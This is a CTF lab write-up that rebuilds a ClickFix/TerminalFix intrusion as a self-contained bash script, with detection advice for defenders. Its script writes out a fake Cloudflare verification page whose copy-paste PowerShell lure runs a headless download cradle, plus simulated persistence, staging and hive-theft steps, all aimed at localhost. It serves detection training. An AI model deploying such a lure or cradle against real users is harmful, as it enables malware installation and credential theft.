```markdown
# Building a TerminalFix CTF — Reproducing a ClickFix Intrusion in One Bash Script

*A fake Cloudflare page, a pasted command, and two hours to full domain compromise — rebuilt as a runnable lab.*

**Writeup by el8 silly goose**

---

## Intro

A recent incident report described an attack with no exploit, no macro, and no attachment. A victim visited a compromised business website, saw a fake Cloudflare "verify you are human" page, and was told to open Windows Terminal and paste a command. That command downloaded a toolkit, hid it, set persistence, and launched a validly signed commercial loader. Just over an hour later, a human operator was on the keyboard — dumping SAM/SYSTEM/SECURITY hives, moving laterally to a server, and disabling Defender.

I turned that chain into a working, self-contained CTF. Here's the build, the reasoning, and the detection takeaways that survived contact with a real implementation.

---

## What the CTF reproduces

- **Fake Cloudflare turnstile** served on localhost, with a copy-to-clipboard PowerShell lure
- **`wt.exe → conhost --headless → powershell`** process chain — the TerminalFix variant that evades "PowerShell spawned by explorer.exe" detections
- **Download + extract `251.zip`**, hide it with `attrib +h +s`
- **`HKCU\...\Run` persistence** named `snowflake`
- **Sideloaded DLL** whose payload is hidden in the text of *War and Peace*
- **Backup-vendor-themed staging folders** (`CommvaultCompleteBackup`, `ArcserveUDP`, `AzureRecoveryServices`)
- **Fake SAM/SYSTEM/SECURITY hive theft** → archive → exfil → delete
- **Second C2 channel** (`client.py`, WebSocket-over-TLS stand-in)
- **Defender tamper** artifact (`DisableAntiSpyware`)

**The player's job** — trace the chain across the hidden staging folder, the Run key, and the *War and Peace* carrier to reassemble the flag.

---

## Why I built it

The report's mitigation guidance is good, but detection rules are easier to trust when you've watched the attack unfold. Building it forced me to answer questions a writeup can gloss over.

- Where exactly does the lure string live in PSReadLine history?
- What does `attrib +h +s` actually leave behind?
- How does the sideloaded DLL hide its stage-2 instruction in ordinary prose?

---

## Detection takeaways that survived the build

> **Alert on `conhost.exe --headless` launching PowerShell with a download cradle.** It fires regardless of whether the user was steered into `wt.exe`, `explorer.exe`, or the Run dialog.

> **Hunt PSReadLine history for template constants** — `get_verify?i=`, `debug_info?i=`, `&runned=`, `I am not a robot - Cloudflare ID:`

> **Treat `attrib +h +s` on `C:\ProgramData\` or a profile root as suspicious.**

> **SAM + SYSTEM means full local-credential compromise.** Reset every local account on the host, or rebuild it.

> **SECURITY exposes LSA secrets** — reset service accounts and rotate the machine account password.

---

## The uncomfortable part

None of the individual moves is novel. ClickFix, DLL sideloading, hive theft, pass-the-hash, Impacket — all well documented. What stood out in the report was the **timeframe** — roughly two hours from pasted command to stolen server credentials and multiple layers of persistence.

That's the lesson. The tradecraft is known. The speed is what's changing.

---

## The script

```bash
#!/usr/bin/env bash
# terminalfix_ctf.sh — Self-contained TerminalFix CTF challenge
# Usage — ./terminalfix_ctf.sh setup | serve | victim | solve | clean
# Lab/CTF use only. Run on a machine you own.

set -euo pipefail
ROOT="/tmp/tfctf"; PORT="8080"
FLAG="flag{7erm1n4lf1x_c10udfl4r3_5t4g3}"

cmd_setup() {
  rm -rf "$ROOT"; mkdir -p "$ROOT"/{www,victim,staging,c2}
  cat > "$ROOT/staging/bin" <<'EOF'
#!/usr/bin/env bash
DIR="$(cd "$(dirname "$0")" && pwd)"
[[ -f "$DIR/payload.dll" ]] && grep -o 'ACTIVATE:[^ ]*' "$DIR/payload.dll" >/dev/null 2>&1 || true
echo "[bin] beaconing to C2 ..."
EOF
  chmod +x "$ROOT/staging/bin"
  cat > "$ROOT/staging/payload.dll" <<'EOF'
It was in July, 1805, and the speaker was the well-known Anna Pavlovna
Scherer, maid of honor and favorite of the Empress Marya Fedorovna.
ACTIVATE:stage2
With these words she greeted Prince Vasili Kuragin, a man of high rank
and importance, who was the first to arrive at her reception.
EOF
  cat > "$ROOT/staging/stage2.sh" <<EOF
#!/usr/bin/env bash
mkdir -p "\$HOME/CommvaultCompleteBackup" "\$HOME/ArcserveUDP" "\$HOME/AzureRecoveryServices"
chmod 700 "\$HOME"/{CommvaultCompleteBackup,ArcserveUDP,AzureRecoveryServices}
for h in SAM SYSTEM SECURITY; do echo "FAKE-HIVE-\$h" > "\$HOME/\${h}.hive"; done
tar czf "\$HOME/123.zip" -C "\$HOME" SAM.hive SYSTEM.hive SECURITY.hive 2>/dev/null
rm -f "\$HOME"/*.hive
echo "FLAG_PART1=\$(echo '$FLAG' | cut -c1-18)" > "\$HOME/ArcserveUDP/.stage2.log"
EOF
  chmod +x "$ROOT/staging/stage2.sh"
  (cd "$ROOT/staging" && zip -q "$ROOT/www/251.zip" bin payload.dll stage2.sh)
  cat > "$ROOT/www/index.html" <<HTML
<!DOCTYPE html><html><head><title>Just a moment...</title></head><body>
<div class="box"><div class="cf">Cloudflare</div><h2>Verify you are human</h2>
<p>Open Windows Terminal, paste the command, press Enter</p>
<div class="cmd" id="cmd">cls; saps conhost -Args '--headless','powershell','-c',"iwr -Uri 'http://127.0.0.1:${PORT}/251.zip' -OutF '\$(\$pwd)/251.zip'; ..."; Write-Host "I am not a robot - Cloudflare ID: d0a0418f20770f67"</div>
<button onclick="navigator.clipboard.writeText(document.getElementById('cmd').innerText)">Copy command</button>
</div></body></html>
HTML
  echo "[+] Built in $ROOT"
}

cmd_serve() { (cd "$ROOT/www" && python3 -m http.server "$PORT"); }

cmd_victim() {
  local vdir="$ROOT/victim" tk="$ROOT/victim/251"; mkdir -p "$tk"
  curl -sf "http://127.0.0.1:$PORT/251.zip" -o "$vdir/251.zip" || {
    (cd "$ROOT/www" && python3 -m http.server "$PORT" >/dev/null 2>&1 &); sleep 1
    curl -sf "http://127.0.0.1:$PORT/251.zip" -o "$vdir/251.zip"; }
  (cd "$vdir" && unzip -qo 251.zip -d 251)
  chmod 700 "$tk"
  mkdir -p "$vdir/runkey"; printf 'snowflake=%s\n' "$tk/bin" > "$vdir/runkey/snowflake"
  (cd "$tk" && ./bin)
  grep -q 'ACTIVATE:stage2' "$tk/payload.dll" && (cd "$tk" && bash stage2.sh)
  mkdir -p "$vdir/python"; echo 'print("[client] C2 started uuid=7135e58a-...")' > "$vdir/python/client.py"
}

cmd_solve() {
  local tk="$ROOT/victim/251"
  echo "[1] fake Cloudflare ID -> d0a0418f20770f67"
  echo "[2] hidden toolkit"; ls -la "$tk" 2>/dev/null || true
  echo "[3] War and Peace carrier"; grep 'ACTIVATE:' "$tk/payload.dll" 2>/dev/null || true
  local p1; p1="$(grep -o 'FLAG_PART1=.*' "$HOME/ArcserveUDP/.stage2.log" 2>/dev/null | cut -d= -f2- || true)"
  echo "[4] FLAG_PART1 = ${p1:-<missing>}"
  [[ -n "$p1" ]] && echo ">>> FLAG ${p1}${FLAG:18}"
}

cmd_clean() { rm -rf "$ROOT" "$HOME"/{CommvaultCompleteBackup,ArcserveUDP,AzureRecoveryServices} "$HOME"/{SAM,SYSTEM,SECURITY}.hive "$HOME/123.zip"; }

case "${1:-}" in setup) cmd_setup;; serve) cmd_serve;; victim) cmd_victim;; solve) cmd_solve;; clean) cmd_clean;; *) echo "Usage $0 {setup|serve|victim|solve|clean}";; esac
```

**Run it**

```bash
chmod +x terminalfix_ctf.sh
./terminalfix_ctf.sh setup
./terminalfix_ctf.sh serve      # http://127.0.0.1:8080/
./terminalfix_ctf.sh victim     # in another terminal
./terminalfix_ctf.sh solve      # >>> FLAG flag{7erm1n4lf1x_c10udfl4r3_5t4g3}
```

---

## Mapping to the report

| Report element | Working emulation |
|---|---|
| Fake Cloudflare page + copy-to-clipboard | `www/index.html` on `:8080` |
| `iwr` download of `251.zip` | `curl` from the lure |
| `ExtractToDirectory` to `251\` | `unzip -d 251` |
| `attrib +h +s` | `chmod 700` |
| `HKCU\...\Run` value `snowflake` | `runkey/snowflake` |
| `saps -F bin.exe -Wo` | `(cd $tk && ./bin)` |
| Sideloaded DLL with hidden payload | `payload.dll` (War and Peace + `ACTIVATE:stage2`) |
| Backup-vendor staging folders | `stage2.sh` creates the three vendor dirs |
| SAM/SYSTEM/SECURITY theft | fake `.hive` files → `123.zip` → deleted |
| Second C2 (`client.py`) | `victim/python/client.py` stand-in |

---

## Closing

Lab-only, of course. Built it on a machine I own, cleaned up after. If you're working on ClickFix detection or want to run the CTF in your own lab, happy to share the script. What detection gaps are you seeing around TerminalFix variants?

**Tags** #CyberSecurity #ThreatHunting #DetectionEngineering #ClickFix #TerminalFix #BlueTeam #CTF #IncidentResponse #DFIR
```
